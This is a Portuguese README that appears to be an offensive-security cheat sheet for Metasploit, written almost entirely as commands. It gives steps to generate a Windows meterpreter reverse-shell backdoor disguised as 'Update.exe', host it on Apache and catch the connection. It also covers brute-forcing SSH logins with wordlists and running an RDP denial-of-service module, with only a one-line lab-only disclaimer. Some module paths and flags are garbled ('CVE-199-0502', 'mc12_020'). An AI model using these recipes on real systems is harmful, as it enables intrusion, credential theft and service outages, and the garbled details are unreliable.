# 📘 README — Guia de Backdoors e Ataques (Metasploit)

Documentação de técnicas de segurança ofensiva com Metasploit Framework.

---

## 📄 Backdoor-Update.md

**Adicionando backdoor em um executável**

1. `msfvenom -p windows/meterpreter/reverse_tcp -a x86 -platform windows -f exe LHOST=<IP> LPORT=4444 -o Update.exe`
2. `service apache2 start` → `cp Update.exe /var/www/html`
3. `msfconsole` → `use multi/handler` → `set payload windows/meterpreter/reverse_tcp` → `set LHOST/LPORT` → `run`

**O que faz:** gera um backdoor (reverse shell) em um `.exe`, hospeda no Apache e recebe a conexão no atacante.

---

## 🔑 Exploit-SSH.md

**Exploração via SSH (DoS/Login)**

1. `search ssh_login` → `use auxiliary/scanner/detail/CVE-199-0502`
2. `nano user.txt` / `nano password.txt`
3. `set rhosts <IP>` → `set USER_FILE /home/kali/user.txt` → `set PASS_FILE /home/kali/password.txt` → `exploit`

**O que faz:** testa credenciais SSH com wordlists e explora o serviço.

---

## 💥 Ataque-DoS-RDP.md

**Ataque DoS por RDP**

1. `msfconsole` → `search rdp` → `use auxiliary/dos/windows/rdp/mc12_020_maxchannelids`
2. `set rhosts <IP>` → `run`

**O que faz:** executa um ataque de negação de serviço (DoS) no RDP.

---

## ⚠️ Aviso

Uso apenas em **laboratórios autorizados**. Técnicas mal aplicadas podem causar danos reais.
